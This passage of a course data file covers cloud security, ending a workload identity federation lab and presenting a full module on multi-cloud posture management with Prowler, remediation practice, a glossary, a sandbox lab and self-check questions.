        "In the repository, add a workflow with `permissions: id-token: write` and `contents: read`, using `google-github-actions/auth@v2` with `workload_identity_provider: projects/PROJECT_NUMBER/locations/global/workloadIdentityPools/gh-pool/providers/github`, then `google-github-actions/setup-gcloud@v2`, then `gcloud storage ls gs://YOURNAME-wif-lab`.",
        "Run the workflow and confirm the bucket listing appears in the log. No secret is stored in the repository.",
        "Test the guard: fork or copy the workflow into a second repository you own and run it; it should fail because of the attribute condition.",
        "In Logs Explorer, search for the Security Token Service exchange and the storage access, and note the subject shown.",
        "Clean up: delete the provider, the pool and the bucket."
      ],
      "verify": "The workflow in the pinned repository lists the bucket without any stored key, the same workflow from a different repository is rejected, and the token exchange appears in Cloud Logging."
    },
    "resources": [
      {"t": "Workload Identity Federation (Google Cloud)", "u": "https://cloud.google.com/iam/docs/workload-identity-federation", "k": "Docs", "free": true},
      {"t": "Configure Workload Identity Federation with AWS or Azure", "u": "https://cloud.google.com/iam/docs/workload-identity-federation-with-other-clouds", "k": "Docs", "free": true},
      {"t": "Workload identity federation (Microsoft Entra)", "u": "https://learn.microsoft.com/en-us/entra/workload-id/workload-identity-federation", "k": "Docs", "free": true},
      {"t": "Create an OpenID Connect (OIDC) identity provider in IAM", "u": "https://docs.aws.amazon.com/IAM/latest/UserGuide/id_roles_providers_oidc.html", "k": "Docs", "free": true},
      {"t": "What is IAM Roles Anywhere?", "u": "https://docs.aws.amazon.com/rolesanywhere/latest/userguide/introduction.html", "k": "Docs", "free": true},
      {"t": "About security hardening with OpenID Connect (GitHub Actions)", "u": "https://docs.github.com/en/actions/security-for-github-actions/security-hardening-your-deployments/about-security-hardening-with-openid-connect", "k": "Docs", "free": true},
      {"t": "How OpenID Connect works", "u": "https://openid.net/developers/how-connect-works/", "k": "Article", "free": true}
    ],
    "check": [
      {"q": "Why is workload identity federation safer than sharing a service account key with an AWS application?", "a": "A key is a long-lived secret that works from anywhere until someone rotates or deletes it, and it tends to be copied into code, logs and laptops. With federation, nothing secret is stored: the AWS workload proves its identity with its own short-lived role credentials and receives short-lived Google credentials, which expire quickly. Access can be restricted to one specific AWS role, and every exchange is logged on both sides."},
      {"q": "A GitHub OIDC trust policy on an AWS role only checks the audience, not the subject. What is the risk?", "a": "The issuer token.actions.githubusercontent.com is shared by every GitHub repository, so any repository on GitHub, including an attacker's, could get a token with the right audience and assume the role. The trust policy must also check the sub claim, pinning the exact organisation, repository and ideally branch or environment. This misconfiguration has been found in real AWS accounts."},
      {"q": "How would a Google Cloud Run service read from an S3 bucket without AWS access keys?", "a": "Create an IAM OIDC identity provider in AWS for accounts.google.com and a role with a trust policy allowing AssumeRoleWithWebIdentity only for the Cloud Run service account's unique ID and the expected audience. The service fetches a Google-signed ID token from its metadata server with that audience and calls STS AssumeRoleWithWebIdentity to get temporary credentials. The role's permission policy allows read access to only that bucket."},
      {"q": "What is an attribute condition in Google Cloud workload identity federation and why is it important?", "a": "It is a CEL expression evaluated against the incoming token's claims, and the token is rejected unless it is true. It restricts which external identities may use the pool, for example only one GitHub repository or one AWS role ARN. Without it, any identity the issuer can sign tokens for might be able to exchange tokens, relying only on IAM bindings to limit access."},
      {"q": "After moving to federation, what else must you do to finish the job?", "a": "Delete the old long-lived keys and secrets, and prevent new ones with organization policies, SCPs and Azure policies or app settings. Check logs to confirm nothing still uses the old keys before deletion. Add monitoring for token exchanges from unexpected subjects and review the target roles' permissions for least privilege."}
    ]
  },
  "m-cspm": {
    "bg": "Most cloud breaches come not from clever exploits but from misconfiguration: a public bucket, an open database port, an admin key on a laptop, logging switched off. With hundreds of accounts, subscriptions and projects across three clouds, nobody can check those settings by hand. Cloud security posture management (CSPM) tools emerged in the late 2010s to continuously compare every cloud resource's configuration against best-practice rules and compliance frameworks such as the CIS Benchmarks. They grew into broader cloud-native application protection platforms (CNAPP) that also look at workloads, identities and attack paths. This phase's project, a Prowler scan across AWS, Azure and Google Cloud with merged findings, is exactly the daily work of a cloud security engineer in a multi-cloud company.",
    "explain": [
      "You met single-cloud posture tools already: AWS Config and Security Hub (s-detect, s-gov), Defender for Cloud (m-azuresec) and Security Command Center (m-gcpsec). This topic is about running posture management across all three clouds and, more importantly, turning thousands of findings into fixed risks.",
      {"h": "What CSPM does"},
      {"ul": [
        "**Inventory**: discover every account, subscription, project and resource, including ones nobody told the security team about.",
        "**Assess**: run checks against benchmarks such as the CIS Foundations Benchmarks for AWS, Azure and Google Cloud, provider frameworks (AWS Foundational Security Best Practices, Microsoft cloud security benchmark) and compliance mappings (ISO 27001, PCI DSS, SOC 2).",
        "**Prioritise**: rank findings by severity and context. A public bucket holding website images matters less than a VM with a public IP, a known exploitable vulnerability and an admin role, a combination often called a **toxic combination** or **attack path**.",
        "**Remediate and prevent**: send findings to owners, fix them (ideally in infrastructure as code), and add preventive guardrails so the same mistake cannot recur.",
        "**Report**: show trends to management and auditors."
      ]},
      {"h": "Tools"},
      {"ul": [
        "**Prowler**: open-source, Python-based, with checks for AWS, Azure, Google Cloud, Kubernetes, Microsoft 365 and more, and many compliance frameworks. It can output CSV, HTML and JSON in OCSF format (which you met in r-siem), and send findings to Security Hub.",
        "**ScoutSuite** (NCC Group): open-source, multi-cloud, produces an HTML report.",
        "**Cloud Custodian**: open-source rules engine (a CNCF project) where YAML policies both find and fix issues, for example stopping untagged instances.",
        "**Steampipe**: queries cloud APIs with SQL, useful for custom checks.",
        "**Native multi-cloud**: Defender for Cloud connects AWS and Google Cloud; SCC Enterprise covers AWS; Security Hub focuses on AWS.",
        "**Commercial CNAPPs**: Wiz, Palo Alto Prisma Cloud, Orca and others, which add agentless vulnerability scanning, identity analysis and attack-path graphs, and increasingly AI assistants that explain findings and suggest fixes."
      ]},
      {"h": "Running Prowler across three clouds"},
      "Give each scan a dedicated, read-only identity: in AWS the managed `SecurityAudit` and `ViewOnlyAccess` policies; in Azure the Reader role on the subscription plus the Entra directory read permissions listed in Prowler's docs; in Google Cloud the viewer roles listed in Prowler's docs. Never use an admin identity for scanning.",
      {"code": "pip install prowler\nprowler -v\n\n# AWS: uses your current AWS profile\nprowler aws --profile sandbox -M csv json-ocsf html\nprowler aws --list-compliance\n\n# Azure: reuse your az login session\naz login\nprowler azure --az-cli-auth -M csv json-ocsf html\n\n# Google Cloud: uses Application Default Credentials\ngcloud auth application-default login\nprowler gcp --project-ids my-lab-12345 -M csv json-ocsf html", "lang": "bash"},
      "Reports land in an `output` folder. Because the JSON output uses the same OCSF structure for all three clouds, you can merge them with a short Python script (load each file, keep only failed findings, add a `cloud` column, write one CSV) or load them into Athena or a spreadsheet. Check option names with `prowler --help` for your version, as flags change between releases.",
      {"h": "From findings to fixed risk"},
      "The first scan of a real environment often produces thousands of failed checks, and a raw list overwhelms teams. A workable process:",
      {"ul": [
        "**Group** findings by check, not by resource: 'storage public access' across 40 resources is one problem with one fix pattern.",
        "**Rank** by exploitability and impact: internet exposure, identity privilege, sensitive data and known vulnerabilities together come first. Critical findings in production beat medium findings in sandboxes.",
        "**Assign owners** using tags or the account and subscription structure, and track work in the normal ticketing system (ServiceNow or Jira) with due dates by severity.",
        "**Fix at the source**: change the Terraform module, not just the console setting, or the next deployment brings the problem back.",
        "**Prevent**: add an SCP, Azure Policy deny, organization policy or Checkov rule in the pipeline (topic d-policy) for each top issue.",
        "**Handle exceptions formally**: some findings are accepted risks; record who accepted, why, and until when, and mute them in the tool with that note.",
        "**Measure**: track open critical findings, mean time to remediate and the pass rate per framework over time."
      ]},
      {"h": "Common mistakes"},
      {"ul": [
        "Scanning only the accounts you know about; use organization-level discovery in each cloud.",
        "Treating CSPM as a compliance tick-box and never fixing anything.",
        "Running scanners with admin credentials, or storing scan keys insecurely.",
        "Fixing in the console, so infrastructure as code overwrites the fix.",
        "Ignoring identity findings (unused admin roles, old keys), which are often the real attack paths."
      ]}
    ],
    "terms": [
      ["CSPM", "Cloud security posture management: continuous checking of cloud resource configurations against security best practices and compliance rules."],
      ["CNAPP", "Cloud-native application protection platform: a product combining CSPM with workload protection, identity analysis and code or pipeline scanning."],
      ["CIS Benchmarks", "Consensus-based secure configuration guides from the Center for Internet Security, including Foundations Benchmarks for AWS, Azure and Google Cloud."],
      ["Posture", "The overall security state of an environment's configuration at a point in time."],
      ["Prowler", "An open-source security assessment tool with checks and compliance frameworks for AWS, Azure, Google Cloud, Kubernetes and more."],
      ["ScoutSuite", "An open-source multi-cloud auditing tool from NCC Group that collects configuration data and produces an HTML report."],
      ["Cloud Custodian", "An open-source CNCF rules engine where YAML policies find and automatically fix non-compliant cloud resources."],
      ["Toxic combination", "Several findings on the same resource that together create a serious, exploitable risk, such as public exposure plus a vulnerability plus a privileged role."],
      ["Attack path", "A chain of weaknesses an attacker could follow from an entry point to a valuable target, shown by some posture tools as a graph."],
      ["Risk acceptance", "A documented decision by an accountable owner to leave a known risk unfixed for a stated reason and time."],
      ["Mean time to remediate", "The average time between a finding being raised and it being fixed, a key posture metric."],
      ["Application Default Credentials", "Google Cloud's standard way for tools and libraries to find credentials automatically, for example from `gcloud auth application-default login`."]
    ],
    "lab": {
      "title": "Prowler across your AWS, Azure and Google Cloud sandboxes",
      "cost": "Free tier",
      "steps": [
        "Use only your own sandbox AWS account, Azure free subscription and Google Cloud project, each with a budget alert. Install Prowler in a Python virtual environment: `python -m venv prowler-env`, activate it, then `pip install prowler`.",
        "AWS: create a read-only IAM role or user with `SecurityAudit` and `ViewOnlyAccess`, configure it as profile `sandbox-audit`, and run `prowler aws --profile sandbox-audit -M csv json-ocsf html`.",
        "Azure: run `az login` with your account (which has Reader or higher on your own subscription) and `prowler azure --az-cli-auth -M csv json-ocsf html`. If directory checks fail, read the permissions section of Prowler's Azure docs.",
        "Google Cloud: run `gcloud auth application-default login`, then `prowler gcp --project-ids YOUR_PROJECT_ID -M csv json-ocsf html`.",
        "Open the three HTML reports and note the number of failed checks by severity in each.",
        "Write a short Python script that loads the three OCSF JSON files, keeps failed findings, adds a cloud column and writes `merged.csv`, then sort it by severity.",
        "Pick the top three risks across all clouds, fix them (for example enable MFA on the AWS root user, restrict an NSG rule, remove a default network firewall rule) and re-run the relevant scan to confirm they pass.",
        "For each fix, write the preventive control you would add (SCP, Azure Policy, organization policy or Checkov rule). Delete the audit user's access key when finished."
      ],
      "verify": "Your merged.csv contains failed findings from all three clouds, and the re-run scans show your three chosen checks changed from FAIL to PASS."
    },
    "resources": [
      {"t": "Prowler documentation", "u": "https://docs.prowler.com/", "k": "Docs", "free": true},
      {"t": "Prowler on GitHub", "u": "https://github.com/prowler-cloud/prowler", "k": "Tool", "free": true},
      {"t": "CIS Benchmarks", "u": "https://www.cisecurity.org/cis-benchmarks", "k": "Docs", "free": true},
      {"t": "ScoutSuite", "u": "https://github.com/nccgroup/ScoutSuite", "k": "Tool", "free": true},
      {"t": "Cloud Custodian documentation", "u": "https://cloudcustodian.io/docs/", "k": "Docs", "free": true},
      {"t": "Connect AWS accounts to Microsoft Defender for Cloud", "u": "https://learn.microsoft.com/en-us/azure/defender-for-cloud/quickstart-onboard-aws", "k": "Docs", "free": true},
      {"t": "Wiz Cloud Security Championship", "u": "https://cloudsecuritychampionship.com/", "k": "Lab", "free": true}
    ],
    "check": [
      {"q": "Your first Prowler scan of the company's 60 AWS accounts shows 12,000 failed checks. What do you do next?", "a": "I would not send 12,000 tickets. I would group findings by check, filter to production and critical or high severity, and highlight toxic combinations such as internet exposure plus admin privileges or sensitive data. Then I would assign the top ten issue types to owners with fix patterns in Terraform, add preventive guardrails for each, and track the trend of critical findings week by week."},
      {"q": "What is the difference between CSPM and CNAPP?", "a": "CSPM checks the configuration of cloud resources against rules and benchmarks. CNAPP is a broader platform that adds workload protection (vulnerability and runtime scanning of VMs and containers), identity entitlement analysis, infrastructure-as-code and pipeline scanning, and attack path analysis linking them. CSPM is one component of a CNAPP."},
      {"q": "A finding says an S3 bucket is public, but the team says it hosts the public website. How do you handle it?", "a": "Confirm the bucket contains only intended public content and that write access is not public. If the use is legitimate, record a risk acceptance or exception with the owner, reason and review date, and suppress the finding with that note so it does not keep alerting. Better still, suggest serving it through CloudFront with origin access control so the bucket itself can be private."},
      {"q": "Why should posture scanning use read-only credentials, and which would you use in each cloud?", "a": "A scanner's credentials sit on a machine or pipeline and are attractive to attackers; read-only access limits the damage if they leak and prevents the tool from changing anything by accident. In AWS I would use the SecurityAudit and ViewOnlyAccess managed policies on a role, in Azure the Reader role plus the directory read permissions the tool needs, and in Google Cloud viewer-level roles, ideally all through federation rather than stored keys."},
      {"q": "How do you stop the same misconfiguration coming back after it is fixed?", "a": "Fix it in the infrastructure-as-code source rather than the console, then add a preventive control at the right layer: an SCP or RCP in AWS, an Azure Policy with Deny, a Google Cloud organization policy, and a policy-as-code check such as Checkov in the pipeline. Continuous CSPM scans then act as the detective backstop that catches anything the preventive controls miss."}
    ]
  }
});
